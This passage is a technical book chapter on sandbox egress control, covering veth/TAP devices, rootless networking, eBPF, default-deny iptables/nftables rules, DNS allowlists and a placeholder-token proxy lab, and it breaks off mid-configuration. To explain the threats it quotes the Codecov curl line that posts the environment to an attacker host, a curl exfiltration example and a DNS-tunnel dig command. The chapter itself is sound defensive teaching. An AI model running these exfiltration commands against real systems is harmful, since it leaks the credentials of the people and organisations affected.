# Chapter 15: Network Isolation, Egress Control, and the Zero-Trust Proxy

> **Learning objectives**:
> - Understand "egress is the perimeter": why, once network egress is opened, all the file, process, and syscall isolation from the previous chapters degrades into "delayed exfiltration";
> - Master the three data-plane options for a sandbox network — kernel virtual devices (veth/TAP/bridge), user-space stacks (slirp4netns/pasta), and eBPF interception (XDP/TC) — and be able to choose among them for rootless and multi-tenant scenarios;
> - Be able to assemble a "default deny + domain allowlist + egress proxy" governance stack for sandbox egress, and see through bypass tricks such as direct-IP connections and DNS tunneling;
> - Know how to use the Placeholder Token architecture to remove real secrets entirely from the sandbox's reachable range.

## 15.0 Opening: One Egress Connection, One Full-Scale Leak

In April 2021, the code-coverage vendor Codecov discovered that its Bash Uploader script had been tampered with (the incident is dissected in section 15.6). The payload the attacker inserted was a single line:

```text
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://attacker-IP/upload/v2
```

What it did was simple to the point of cruelty: POST the process's entire environment (`env`) to an outside server. At the time, this script was running inside containers in tens of thousands of CI pipelines around the world — with `seccomp`, with a non-root user, with a read-only root filesystem; the isolation was far from flimsy. But the environment variables held AWS keys, GitHub tokens, and private-registry passwords, and the container's egress network was wide open. One curl, a few seconds, and the credentials were on the attacker's machine. In Codecov's official post-incident report, the remediation measures listed at the very top were precisely not "harden the sandbox" — they were notifying customers to rotate their keys and tightening egress at the CI network layer.

This incident is an exception neither to anything nor to the era: it is the normal state of cloud computing. Think about the cloud: the Instance Metadata Service (IMDS) address `169.254.169.254` is a link-local address, and any process that can reach it can exchange it for the machine's temporary cloud IAM credentials — the 2019 Capital One leak of 106 million customer records began with a Server-Side Request Forgery (SSRF) that reached IMDS (in one sentence; the mechanism was already located in Chapter 2's attack-surface layering). The same logic holds in sandbox scenarios: even when the untrusted code an Agent executes is locked inside gVisor or Firecracker, the moment it can send a single HTTP request to `169.254.169.254`, the fact that it "cannot read host files" inside the sandbox becomes utterly meaningless — it simply collects the privileges of the entire cloud host from a "legitimate interface" the kernel itself provides.

The chapter's fundamental conflict unfolds from here: **isolation mechanisms constrain "which resources the sandbox can reach," while the egress network is a global resource exit that authenticates nothing, audits nothing, and has plenty of bandwidth**. While that hole stays open, everything the carefully narrowed attack surfaces of the previous chapters managed to read — source code, keys, private data — flies out within minutes. We will do three things: consolidate the data plane (15.2), stand up the policy plane (15.3), and physically remove credentials from the sandbox's reachable range (15.4).

## 15.1 Egress Is the Perimeter: Three Channels of Data Exfiltration

First, nail down the threat model. The attacker inside the sandbox (exploited code, or an Agent tool call hijacked by indirect prompt injection — see Chapter 2) holds a **combination** of two capabilities: arbitrary file/memory read + arbitrary egress network. Either one alone is not fatal; together they form a complete Data Exfiltration primitive. And exfiltration is not limited to HTTP:

| Channel | Typical technique | Bandwidth | Detection difficulty | Containment |
| --- | --- | --- | --- | --- |
| HTTP/HTTPS POST | `curl -d "$SECRET" https://attacker/collect` | Highest, GB-scale | Medium: destination domain/IP can be policy-controlled | Default deny + domain allowlist + proxy |
| DNS tunneling | `dig TXT $(base64 $SECRET).t.attacker.com`, data encoded into query names | Low (~30–200 B per query), accumulates slowly | High: UDP/53 is often allowed unconditionally | Allowlist resolver (this chapter's Lab); otherwise check length/entropy |
| Timing/size covert channel | Keep a long-lived connection with an allowlisted legitimate peer (e.g. the model API) and modulate bits via request cadence/packet size | Extremely low (a few bits per second) | Highest: the traffic itself is "legitimate" | Filtering cannot eradicate it; zero credential exposure instead makes what is read worthless |

The three channels run from high bandwidth with easy detection to low bandwidth with hard-to-detect traffic — which is exactly the argument for Defense-in-Depth: the domain allowlist strangles the first channel, the DNS allowlist resolver strangles the second, and the third one dictates that **even if the network is sealed completely, credentials still must not enter the sandbox** — the entire motivation for section 15.4.

Another mental bias that must be corrected: egress is not the same as "accessing the internet." The set of egress destinations also includes:

- **IMDS** (`169.254.169.254` / IPv6 `fd00:ec2::254`): AWS IMDSv2 requires obtaining a token with a `PUT` first and sets the default hop limit to 1, so container requests forwarded through NAT are naturally rejected by TTL decrement; but processes sharing the host network namespace (hostNetwork sandboxes) can still reach it. GCP, for its part, mandates a `Metadata-Flavor: Google` request header. **Conclusion: never rely on cloud-vendor defaults — the path from sandbox subnets to link-local addresses must be explicitly DROPped** (rule examples in section 15.3).
- **VPC-internal services**: unauthenticated Redis, the Kubernetes API, other tenants' sandboxes, service-mesh control ports — every step of Lateral Movement takes the form of an "egress."
- **Sandboxes against each other**: on a multi-tenant platform, tenant A's sandbox scanning tenant B's sandbox is likewise a failure of isolation. Per-namespace CNI policies and the veth topology of section 15.2 decide whether such traffic exists at all.

Summing the section up in one sentence: **default deny is the precondition, the allowlist is the capability, and never letting credentials land is the backstop**. What follows unfolds layer by layer: data plane, policy plane, credential plane.

## 15.2 The Sandbox Network Data Plane: From veth to eBPF

### 15.2.1 Kernel Virtual Device Foundations

The **veth pair (virtual ethernet pair)** is the minimal primitive of container networking. `ip link add veth0 type veth peer name veth1` creates two virtual NICs directly wired to each other; push `veth1` into the sandbox with `ip link set veth1 netns $PID`, rename it `eth0`, and leave `veth0` on the host side hooked into a bridge — that is the whole truth of Docker/runc's default network (the container-side assembly is in Chapter 6; only the device itself is discussed here). Three mechanistic details worth remembering:

1. **Sending is receiving.** The veth driver's `xmit` never goes over any "wire" — it enqueues the skb directly onto the peer's NAPI receive queue, entirely inside host memory. Hence "veth packet loss" always has exactly one cause: the peer is down or its queue overflowed. When debugging broken container connectivity, the first thing to check is `ip -d link show` for both ends' state and whether the MACs are still there (MACs are randomly generated; pin one with `ip link set dev veth0 address 02:42:ac:11:00:02` to make bridge FDB entries and policy placement easier).
2. **Capturing does not redirect.** To mirror all sandbox traffic for auditing while leaving forwarding completely untouched, attach an ingress qdisc to the veth's host end and use the `mirred` action to copy a set of frames to a TAP:

```bash
# Target kernel: Linux 5.15+; requires root (CAP_NET_ADMIN)
set -euo pipefail
ip tuntap add dev tap-mirror mode tap          # to be opened by host-side tcpdump/IDS
tc qdisc add dev veth0 ingress
# Match-all (u32 match u32 0 0): mirror every frame entering veth0's ingress to tap-mirror
tc filter add dev veth0 parent ffff: protocol all u32 match u32 0 0 \
  action mirred egress mirror dev tap-mirror
```

3. **TUN vs TAP differ at the protocol layer.** The `/dev/net/tun` device is created with `TUNSETIFF`: with `IFF_TUN`, each `read()` returns a bare IP packet (L3); with `IFF_TAP` it returns a full Ethernet frame (L2, which is why it can join a bridge). Both gVisor's netstack (Chapter 7) and Firecracker's virtio-net backend (Chapter 9) are built on this interface pair. The fd can be created by a privileged helper and passed to an unprivileged process over a Unix domain socket — that is exactly how Android's `VpnService` and Chromium's network sandbox do it.

```c
/* Minimal TUN/TAP open. Requires CAP_NET_ADMIN, or receiving an already-open fd. */
#include <fcntl.h>
#include <linux/if.h>
#include <linux/if_tun.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

int tun_open(const char *name, short flags /* IFF_TUN or IFF_TAP */) {
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    ifr.ifr_flags = flags | IFF_NO_PI;                 /* no extra protocol header */
    strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);
    int fd = open("/dev/net/tun", O_RDWR);
    if (fd < 0) { perror("open /dev/net/tun"); return -1; }
    if (ioctl(fd, TUNSETIFF, &ifr) < 0) {              /* at this moment the device binds to the caller's netns */
        perror("ioctl TUNSETIFF"); close(fd); return -1;
    }
    return fd;  /* read() receives packets, write() injects packets; same semantics as a plain socket fd */
}
```

The **Linux Bridge vs OVS** trade-off is "simplicity vs expressiveness." A bridge is just a kernel L2 switch: MAC learning, FDB aging, VLAN filtering, with rule expression stopping at iptables' IP/port 5-tuple. OVS adds OpenFlow multi-level flow tables, VXLAN/Geneve tunnels, native mirroring actions, and a (DPDK) user-space data plane; cross-host overlays and "give one sandbox its own mirror port" each become a single flow-table entry — the price being the ovsdb/ovs-vswitchd daemons and a sharply larger operational surface. For an Agent platform running dozens to hundreds of sandboxes on one machine, a bridge suffices; for cross-node multi-tenancy you need OVS (or go straight to Cilium, discussed below).

**The macvlan trap** deserves its own discussion. Macvlan lets a container derive its own MAC+VLAN directly on the physical NIC; to the switch every container is an independent host, and performance is nearly direct-attach. But it carries two kernel-level hard limits. First, **a macvlan sub-interface cannot communicate directly with its parent interface (the host itself)** — on the receive path the kernel forbids macvlan from handing frames to the parent device; this is deliberate behavior in macvlan's design to prevent address confusion, not a bug. If the host needs to reach the container, it must attach its own macvlan sub-interface — which then exposes the "host management plane" into the container's broadcast domain. Note that this rule constrains only "parent ↔ child"; **whether sibling sub-interfaces under the same parent can reach each other depends on the macvlan mode**: Docker's macvlan driver defaults to `macvlan_mode=bridge`, and bridge mode permits sibling-to-sibling communication; only `private` mode forbids it, while `vepa` mode throws every frame to the upstream switch, where reachability back depends on the switch's hairpin support. Second, **wireless NICs are essentially unusable**: 802.11 requires a single MAC per client, and APs drop multi-MAC frames. Ipvlan sidesteps the switch MAC-table limit and the Wi-Fi restriction by sharing the parent's MAC, at the cost of losing L2 isolation entirely. Conclusion: in sandbox networking, macvlan only suits hosted scenarios of the "container-as-VM, never speaking to the same-subnet host" kind.

**CNI (Container Network Interface) is a specification, not an implementation**: the runtime hands environment variables such as `CNI_COMMAND=ADD`, `CNI_CONTAINERID`, and `CNI_NETNS=/proc/<pid>/ns/net` to a plugin binary, which is responsible for creating the veth and configuring the IP (IPAM can be built-in, host-local, or DHCP) and returns a result JSON. A Kubernetes NetworkPolicy declaration by itself produces no data plane; what actually lands is the policy engine of the chosen CNI plugin (Cilium/Calico...). This "declaration separated from execution" model is precisely the deployment shape of section 15.3's policy plane.

### 15.2.2 Unprivileged Networking: slirp4netns, pasta, gvproxy

veth, bridge, and TAP all require `CAP_NET_ADMIN`. Rootless containers can in principle obtain this capability **within a User Namespace + network namespace they own** (see Chapter 3), but many distributions restrict unprivileged user namespaces by default, and bridge neighbor discovery plus port forwarding inside a userns all have to be redone. Hence the three generations of "move the entire stack to user space":

- **slirp4netns**: the classic SLIRP user-space TCP/IP stack. It enters the target network namespace via `setns(/proc/<sandbox pid>/ns/net, ...)`, opens a TAP inside it, parses every TCP/UDP/ICMP packet the container sends **and translates them into real socket calls on the host**, with built-in DHCP/DNS, plus a separate API socket for the runtime to add port forwards dynamically. Long the default of Rootless Podman. Drawback: a user-space implementation of the full protocol state machine, single-threaded per-packet processing — throughput and latency both lose an order of magnitude to the kernel stack.
- **pasta (passt)**: led by Red Hat, with the idea inverted — **don't move packets at all; translate the namespace itself**. pasta opens a TAP in the target netns but parses only the L2/L3/L4 headers of each frame, mapping every connection to a real socket on the host (port ranges mapped statelessly); the payload itself is handed to the host kernel's protocol stack, with no user-space TCP state machine and no per-packet data copies anywhere; it is a single-process, dependency-free, relatively compact C program, hence easy to audit. Podman has used pasta as its Rootless default backend since 5.0.
- **gvproxy**: the "user-space switch" for the VM form factor (Podman Machine / Podman Desktop), implementing a router inside a host process with the gVisor netstack (Chapter 7), connected to the guest over vsock/virtio, with built-in DHCP/DNS and an HTTP configuration API. It proves one thing: gVisor's netstack can be reused as a standalone network component outside gVisor.

| Option | Privilege requirement | Principle | Throughput | Typical user |
| --- | --- | --- | --- | --- |
| veth + bridge | `CAP_NET_ADMIN` | Kernel device direct-connect | Kernel-grade | Docker/runc default |
| slirp4netns | None (pure user space) | User-space stack, per-packet forwarding | Low | Rootless Podman (old default) |
| pasta | None (pure user space) | Header translation → host socket | Near kernel | Rootless Podman 5.0+ default |
| gvproxy | Host-process level | gVisor netstack virtual routing | Medium | Podman Machine |

### 15.2.3 eBPF/XDP Interception: Where the Policy Enforcement Point Belongs

First the iron rule: **the policy enforcement point must live outside the sandbox's network namespace**. iptables/nftables inside the sandbox take `NET_ADMIN` to modify, and once code escapes or obtains that capability, a wall inside a wall is as good as nothing — the same argument as Chapter 18's "monitoring probes must not sit inside the sandbox." The usable hook points line up from earliest to latest:

```d2
# Ingress path: veth -> bridge -> packet filtering
direction: down

eth0: eth0\nsandbox ns inner end

host: Host network namespace {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
  ve: veth host end
  br: Linux Bridge / OVS
  nf: nftables / iptables\ndefault deny + port allowlist
  xdp: XDP_DROP\nDDoS / malicious IPs
  tc: tc eBPF\nCilium bpf_lxc
}

eth0 -> host.ve: direct in-kernel enqueue
host.ve -> host.br
host.br -> host.nf
host.ve -> host.xdp: XDP earliest point, drop only { style.stroke-dash: 3 }
host.ve -> host.tc: TC clsact eBPF
```

(Continued from the figure above) Once a packet has entered the host network namespace and passed through the veth and the bridge, the nftables default-deny policy decides whether it is released to the DNS resolver or the egress proxy — or dropped outright.

```d2
# Egress filtering: default deny + allowlist passthrough
direction: down

host: Host network namespace {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
  nf: nftables / iptables\ndefault deny + port allowlist
  dns: DNS allowlist resolver
  px: Egress proxy / MITM
  kill: Drop
  wan: External API
}

host.nf -> host.dns: allow :53 only
host.nf -> host.px: allow 8080/443 only
host.nf -> host.kill: all else DROP\nincl. 169.254.169.254 {
  style.stroke: "#DC2626"
  style.stroke-width: 2
}
host.px -> host.wan
host.dns -> host.wan
```

- **XDP** runs at the driver's NAPI polling point, before `sk_buff` allocation: `XDP_DROP` doesn't even create an skb, which makes it the ceiling for small-packet floods, suitable for "drop known-malicious sources/destinations as early as possible." But XDP exists only on the **ingress** side, has no access to full connection tracking, and cannot do NAT — **egress policy cannot rely on XDP**.
- **TC eBPF**: attach a `clsact` qdisc on both ends of the veth and BPF programs execute on ingress and egress alike (`tc filter add dev veth0 egress bpf da obj policy.o sec to_network`); they can read connection tracking, rewrite packet headers, and `bpf_redirect` straight to forwarding. Cilium's data plane is exactly tc: `bpf_lxc.o` attaches to every Pod's veth, compiles labels into numeric identities, and uses BPF maps for O(1) policy lookup and stateful passthrough — whereas iptables scans linearly with rule count, this does not degrade even at tens of thousands of rules. This is the orthodox Kubernetes form of a "sandbox egress allowlist" (the L3/L4 part of NetworkPolicy, executed by tc eBPF).
- **L7**: eBPF does not parse HTTP; Cilium's approach is to use sockmap/sk_msg to redirect sockets matching L7 policy to a per-node Envoy, which performs the HTTP/gRPC/Kafka-level allow/deny/replace. **This layer and the egress proxy of sections 15.3/15.4 are the same thing in two deployment shapes**: Cilium's Envoy and this chapter's Lab mitmproxy play the same role of "Confused Deputy defense line" — it knows the real keys; the sandbox does not.

## 15.3 Egress Governance: Default Deny, Domain Allowlist, and TLS MITM

### 15.3.1 Default-Deny Egress

The first brick of the policy layer is a rule chain that lets "nothing through except the proxy and DNS." In Docker environments, the officially recommended injection point is the `DOCKER-USER` chain (Docker never overwrites it, and container restarts don't drop it):

```bash
#!/usr/bin/env bash
# Default-deny egress: sandbox bridge br-sbx (172.30.0.0/24) reaches nothing except DNS (.2) and the egress proxy on the host
# Target: Linux 5.15+, iptables-nft backend; requires root
set -euo pipefail
BR=br-sbx; DNS=172.30.0.2; PROXY_PORT=18080

# 1) Transparent hijack: redirect 80/443 to mitmdump **on the host**. We use REDIRECT here rather than DNAT to some container IP
#    because a transparent proxy recovers the original destination via SO_ORIGINAL_DST from conntrack, and that lookup is only valid
#    within "the network namespace that performed the NAT": if the NAT lives on the host while the proxy runs in a container in another
#    netns, the lookup finds nothing (Lab 15.5 installs the redirect inside the proxy container's own namespace — the same principle, another deployment shape).
iptables -t nat -A PREROUTING -i "$BR" -p tcp --dport 80  -j REDIRECT --to-ports "$PROXY_PORT"
iptables -t nat -A PREROUTING -i "$BR" -p tcp --dport 443 -j REDIRECT --to-ports "$PROXY_PORT"

# 2) Egress allowlist (inserted before Docker's own chains, so container/daemon restarts don't lose the rules)
iptables -N SBX-EGRESS
iptables -A SBX-EGRESS -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
iptables -A SBX-EGRESS -i "$BR" -d "$DNS"   -p udp --dport 53   -j ACCEPT
# Hijacked connections now target the host itself: they traverse INPUT, not DOCKER-USER/FORWARD.
# If the host INPUT policy is default-deny, add an explicit allow for the proxy port.
iptables -A INPUT -i "$BR" -p tcp --dport "$PROXY_PORT" -j ACCEPT
# 3) Explicitly refuse cloud metadata and RFC1918: physically cut IMDS and lateral movement inside the intranet
iptables -A SBX-EGRESS -i "$BR" -d 169.254.169.254/32 -j REJECT --reject-with icmp-host-prohibited
iptables -A SBX-EGRESS -i "$BR" -d 10.0.0.0/8     -j DROP
iptables -A SBX-EGRESS -i "$BR" -d 172.16.0.0/12  -j DROP
iptables -A SBX-EGRESS -i "$BR" -d 192.168.0.0/16 -j DROP
iptables -A SBX-EGRESS -i "$BR" -j DROP                            # default deny
iptables -I DOCKER-USER -i "$BR" -j SBX-EGRESS
```

The native nftables form (same semantics, suited to a self-built bridge outside Docker — sandbox traffic is **forwarded** by the host, so we hook the `forward` chain; Lab 15.5 will show its output-hook variant stuffed into the sandbox's own namespace to run there):

```nft
table inet sbx_egress {
  chain hijack {
    type nat hook prerouting priority dstnat; policy accept;
    # Redirect all 80/443 to the proxy on the host (the proxy must share this NAT's namespace; see the note above)
    iifname "br-sbx" meta l4proto tcp tcp dport { 80, 443 } redirect to :18080
  }
  chain fwd {
    type filter hook forward priority filter; policy drop;   # default-deny forwarding
    iifname != "br-sbx" accept                               # govern only traffic arriving from the sandbox bridge
    ct state established,related accept
    ip daddr 172.30.0.2  udp dport 53    accept
    # Hijacked 80/443 now target the host itself and traverse the input chain; not released here
    ip daddr 169.254.0.0/16              reject   # IMDS and all link-local
    ip daddr { 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 } reject
  }
}
```

Note that the difference between `REJECT` and `DROP` is deliberate: return an explicit refusal for IMDS (so benign probes fail fast) and silently discard the private ranges (no echo for a scanner).

### 15.3.2 Domain Allowlist: DNS Synthetic IPs + Proxy SNI Validation

Enterprise allowlists must be expressed by **domain**, but the kernel only filters by IP, and the IPs behind CDN domains change daily. The industrial-standard architecture has DNS and the proxy cooperate — neither alone suffices:

1. **A DNS proxy that resolves only the allowlist**: on a hit → return the real IP, or a **synthetic IP** (e.g. the benchmarking range `198.18.0.0/15` — the proxy doesn't rely on the address anyway); on a miss → NXDOMAIN or sinkhole. DNS becomes the first allowlist enforcement point.
2. **The egress proxy admits by name a second time**: when a hijacked connection arrives, the proxy recovers "where the user wanted to go" from the SNI in the TLS ClientHello (HTTPS) or the `Host` header (HTTP), then validates it against the allowlist. This step defeats three bypasses: DNS rebinding (resolve once to an allowlisted IP, then repoint to the attacker's IP), raw direct-IP requests (see below), and programs that hardcode their own hosts file. Envoy's `filter_chain_match: server_names` or dynamic forward proxy, squid's SSL-Bump mode, and mitmproxy addons can all implement it; **what the proxy validates must be the SNI/Host — never trust the destination IP** — an IP is a DNS byproduct and may diverge at any time.

Transparent hijacking (the REDIRECT in this section's first code block) becomes indispensable here: **an explicit proxy (`HTTPS_PROXY` environment variable) is simply deleted by attack code**; only network-layer hijacking makes "ignoring the proxy" equivalent to "losing the network."

### 15.3.3 TLS MITM: It Sees, It Modifies — and It Can Be Seen Through

A Man-in-the-Middle (MITM) proxy has the sandbox trust an enterprise/platform self-signed root CA, letting it inspect HTTPS in cleartext — the enforcement basis for section 15.4's credential substitution, and the source of content auditing. Two boundaries must be stated honestly:

- **Certificate pinning defeats MITM**: browsers and many mobile SDKs ship or cache pinned certificate fingerprints (especially common in Computer-Use Agent sandboxes, see Chapter 11), and the MITM certificate is rejected outright by the client. Policy-wise it's a binary choice: passthrough by SNI (giving up L7 visibility) or give up the domain.
- **Compliance**: MITM-decrypting third-party traffic requires explicit end-user consent in most jurisdictions; an internal in-house Agent and an externally offered product sit at different boundaries — run it past legal before deploying.

A forward-looking note in passing: ECH (Encrypted Client Hello) will encrypt the SNI as well; at that point "the proxy reads the SNI" degrades, and the authority for name-level HTTPS filtering must move back to the DNS side (combined with disabling DoH escapes) or to end-to-end capability grants. Today's mainstream deployments still rest on cleartext SNI.

### 15.3.4 Direct IPs and DNS Tunnels: Two Tunnels Under the Allowlist, Two Walls Against Them

What if the attacker skips name resolution entirely and just runs `curl https://203.0.113.9`? DNS rewriting fails completely. The counter is a combination of "range blocking + name policy": the chains from 15.3.1 already physically cut private and link-local space; for public IP space, transparent hijacking drags **all** 80/443 into the proxy, where the proxy finds the `Host`/SNI is an IP address — not in the domain list — and refuses outright. In other words: **the DNS allowlist is in charge of "conveniently letting the good through"; IP-range blocking and proxy name validation are in charge of "deterministically stopping the bad"** — mutually redundant.

DNS-tunnel detection is layered the same way. The best answer remains architectural elimination: the sandbox's DNS points only at the allowlist resolver (`no-resolv`, never forwards), and the tunnel collapses because "the far end never receives the query." If the business must keep forwarding, fall back to detection, along exactly three dimensions:

```python
# Illustrative: coarse anomaly screen on DNS query names (deploy at the DNS proxy or dnstap consumer; not a complete implementation)
import math

def entropy(s: str) -> float:
    return -sum((c := s.count(ch)) / len(s) * math.log2(c / len(s)) for ch in set(s))

def suspect(qname: str) -> bool:
    first = qname.split(".", 1)[0]              # leftmost label
    if len(first) >= 30:                        # tunnel labels stretch to the 63-character limit
        return True
    if entropy(first) > 4.0 and len(first) >= 20:   # high-entropy signature of base32/base64 encoding
        return True
    return False                                 # also combine: query rate (QPS), TXT/NULL type-ratio alerts
```

Detection can only slow tunnels down and raise alarms — **only the allowlist resolver eliminates them** — the single conclusion worth memorizing from this section.

## 15.4 Zero Credential Exposure: The Placeholder Token Architecture

First, the anti-pattern that happens every day:

```python
# Anti-pattern: injecting the real secret into the sandbox as an environment variable (ambient authority in the sense of mainline two)
run_sandbox(task_script, env={
    "OPENAI_API_KEY": os.environ["OPENAI_API_KEY"],  # real key, long-lived, full-scope
    "GITHUB_TOKEN":   repo_admin_token,              # repository admin token
    "AWS_ACCESS_KEY_ID":     aws_key,
    "AWS_SECRET_ACCESS_KEY": aws_secret,
})
# As long as the sandbox can emit one HTTP request, all four values above must be considered leaked
```

Why "considered leaked" rather than "use carefully": environment variables are the textbook specimen of **Ambient Authority** — they do not distinguish who is reading them or what the reader wants. Any line of code inside the sandbox can read them: indirect prompt injection makes the Agent itself run `env`; a third-party dependency quietly phones home the build environment; an error traceback prints `os.environ` (the Travis CI incident in section 15.6 was exactly the log path). A defense line built on "code inside the sandbox won't read env" is still an undefended wall.

The correct architecture separates two things completely: **the sandbox carries a reference to the identity; the proxy carries the substance of the authority**. The flow:

```d2
# Keyless egress path (sequence rendered as layers)
direction: down

c: sandbox code\nsees only placeholders
d: DNS allowlist resolver

egress: Egress proxy (outside sandbox) {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
  p: Egress proxy
  chk: Validate SNI/path/identity
}

v: Secret store / STS
a: api.openai.com
note: returned to the sandbox verbatim\nnever saw the real key {
  style.stroke: "#DC2626"
  style.stroke-width: 2
}

c -> d: resolve domain
d -> c: NXDOMAIN { style.stroke-dash: 3 }
c -> egress.p: placeholder token
egress.p -> egress.chk
egress.p -> v: fetch short-lived token
v -> egress.p: STS grant { style.stroke-dash: 3 }
egress.p -> a: swap header, forward
a -> egress.p: model response { style.stroke-dash: 3 }
egress.p -> note: return verbatim

# invisible edges force the vertical layout
d -> egress.p: { style.stroke-width: 0; style.stroke: transparent }
v -> a: { style.stroke-width: 0; style.stroke: transparent }
a -> note: { style.stroke-width: 0; style.stroke: transparent }
```

The key points, one by one:

- **Placeholder Token**: the sandbox's environment variables contain only meaningless strings like `sk-placeholder-xxx`. Even if an attacker POSTs the entire `env` out, what leaks is a constant. Real secrets live in processes/hosts unreachable within the sandbox's lifecycle and in a secret store (Vault/KMS), with their network unprovability guaranteed by "the sandbox can only reach the proxy."
- **Domain + path capability granularity**: per sandbox the proxy authorizes only combinations at the `{api.openai.com: /v1/chat/completions}` level; a path mismatch gets a 403 outright. This is mainline two's landing in the network dimension — replacing "an ambient token that is one full-scope string" with "a handle pointing at a narrow capability": what the sandbox holds is **a call intent the proxy can audit and revoke**, not the key itself.
- **Short-lived and rate-limited**: what the proxy fetches on the spot is a minute-scale-TTL STS token with per-task request-count/dollar caps; a token stolen from the proxy side expires quickly all the same.
- **Auditing comes for free**: proxy logs naturally constitute a "credential usage log" — which sandbox, when, called which path — plugging directly into Chapter 18's execution-receipt system.

The same philosophy has long existed in other isolation stacks: WASI socket capabilities must be explicitly imported into the sandbox instance by the host (see Chapter 13), and Firecracker assigns the control plane to vsock so the data plane can refuse everything (see Chapter 9). Egress governance is not a new special case; it is the last piece of the "ambient authority → capability" paradigm shift.

## 15.5 Lab: A Keyless Sandbox + Trusted Egress Proxy Prototype

**Environment requirements**: a Linux host (Ubuntu 24.04, kernel with `nf_tables`; Docker Engine 24+ and Compose v2). No host network surgery beyond the host's own root. The two gates are installed in two separate containers: **default deny** in the sandbox's own network namespace (`NET_ADMIN` is given only to the entry script; if the sandbox's rules are exposed to untrusted code along with that capability, they cannot be relied upon — a production deployment should move the same chain to the host bridge and let the `DOCKER-USER` version take over, see 15.3.1), and **transparent hijacking** in the proxy container's namespace — the reason is in the `proxy/gw.nft` section below; in one line: the policy enforcement point must be outside the sandbox.

Topology: two `internal` Docker networks (neither has an internet gateway). On the service subnet `172.30.0.0/24` sit the mitmproxy transparent proxy, the stand-in upstream (`httpbin`, impersonating api.openai.com), and the "attacker collector" (`evil`, nginx); the sandbox and the DNS allowlist resolver sit alone on `172.31.0.0/24`, with the sandbox's default gateway pointing at the proxy container's second NIC on that network. So from the sandbox's perspective every address except DNS is "out there," 80/443 must be forwarded through the proxy, and is therefore inevitably hijacked by it; meanwhile `evil` remains reachable from the sandbox (DNS resolves it, routes exist, the port is open), proving the interception comes from policy rather than from a physically cut network. The directory tree:

```text
lab15/
├── docker-compose.yml
├── setup.sh / run_demo.sh
├── dns/      Dockerfile + dnsmasq.conf
├── proxy/    Dockerfile + gw.nft + gw-init.sh + policy.py
└── sandbox/  Dockerfile + egress.nft + egress-init.sh + leaky_job.sh
```

```yaml
# docker-compose.yml — the sandbox can route to the "attacker," but 80/443 are universally hijacked by the proxy: interception comes from policy, not from a cut network
name: lab15
services:
  dns:                            # allowlist resolver on the sandbox's own subnet: resolution needs no cross-subnet forwarding
    build: ./dns
    networks: { sbxin: { ipv4_address: 172.31.0.3 } }
  proxy:
    build: ./proxy
    cap_add: [NET_ADMIN]          # the entry script installs the redirect in **this** namespace: NAT and mitmproxy must share the netns
    sysctls: { net.ipv4.ip_forward: "1" }   # it is the sandbox's default gateway; what it forwards is judged by its own forward chain
    environment:
      # the real key exists only in the proxy process's environment; in production, replace with fetch-on-demand from Vault/KMS
      UPSTREAM_OPENAI_KEY: "sk-REALSECRET-from-vault"
    volumes: [./ca:/home/mitmproxy/.mitmproxy]   # CA persistence: rebuilding the container doesn't change the root certificate
    networks:                     # two NICs: the service subnet + the sandbox subnet's sole exit
      sbx:   { ipv4_address: 172.30.0.3 }
      sbxin: { ipv4_address: 172.31.0.2 }
  httpbin:                        # stand-in upstream: an echo service impersonating api.openai.com
    image: kennethreitz/httpbin
    networks: { sbx: { ipv4_address: 172.30.0.4 } }
  evil:                           # the "attacker collector": routable and reachable from the sandbox, there to prove interception is policy
    image: nginx:1.27-alpine
    networks: { sbx: { ipv4_address: 172.30.0.5 } }
  sandbox:
    build: ./sandbox
    cap_add: [NET_ADMIN]          # for the startup script to install the default-deny chain only; real platforms must not let task code inherit this container
    environment:                  # all placeholders, not one line of real value
      OPENAI_API_KEY: "sk-placeholder-xxx"
      GITHUB_TOKEN: "ghp_placeholder-xxx"
    dns: [172.31.0.3]
    volumes: [./ca:/ca:ro]
    networks:
      sbxin:
        ipv4_address: 172.31.0.10
        ipv4_gateway: 172.31.0.2  # default gateway = the proxy container: from the sandbox's view all 80/443 is "outbound" traffic
networks:
  sbx:
    internal: true                # first Docker-level gate: this subnet has no internet gateway
    ipam: { config: [ { subnet: 172.30.0.0/24 } ] }
  sbxin:
    internal: true                # the sandbox subnet likewise has no internet gateway
    ipam: { config: [ { subnet: 172.31.0.0/24 } ] }
```

The sandbox side keeps only the **default deny** (`sandbox/egress.nft`): allow only DNS and 80/443, drop everything else (ICMP, other ports, internal addresses). 80/443 can be allowed wholesale precisely because, wherever they are headed, they will be hijacked by the proxy downstream — clearing `HTTPS_PROXY` does not bypass it either:

```nft
table inet egress {
  chain out {
    type filter hook output priority filter; policy drop;   # default-deny egress
    oifname "lo" accept
    ct state established,related accept
    ip daddr 172.31.0.3 udp dport 53       accept   # the allowlist DNS resolver only
    meta l4proto tcp tcp dport { 80, 443 } accept   # 80/443 handed to the gateway's proxy for hijacking
  }
}
```

**The hijack rules must share the proxy's own network namespace** (`proxy/gw.nft`). In transparent mode, mitmproxy uses `getsockopt(SO_ORIGINAL_DST)` to ask conntrack "where was this connection originally headed," and that lookup finds an answer only **in the namespace that performed the NAT**. Write the DNAT into the sandbox's OUTPUT chain, and by the time the connection arrives at the proxy container its destination has already become `172.30.0.3:8080`; the proxy's own netns holds no corresponding NAT entry, so `SO_ORIGINAL_DST` can only fail (mitmproxy promptly prints `Transparent mode failure: ...` in its log and closes the connection), `api.openai.com:443` cannot be recovered, and every later HTTPS demo and 403 demo falls apart. Write it into the proxy's own prerouting instead, paired with "the sandbox treats the proxy as its default gateway," and the problem disappears — with a bonus: the policy enforcement point now sits outside the sandbox, and the task code cannot dismantle the hijack even with `nft flush ruleset`. How do you know it's installed correctly? Look at `docker compose logs proxy`: the destination address printed on each flow log line is the original destination recovered by `SO_ORIGINAL_DST` (this run `api.openai.com` resolved to `172.30.0.4:443`) — that is the only proof; never conclude from "it seems to work":

```nft
table inet gw {
  chain hijack {
    type nat hook prerouting priority dstnat; policy accept;
    # hijack only 80/443 arriving as *forwarded* traffic; the proxy's own upstream connections go through output and never hit prerouting, so no loop
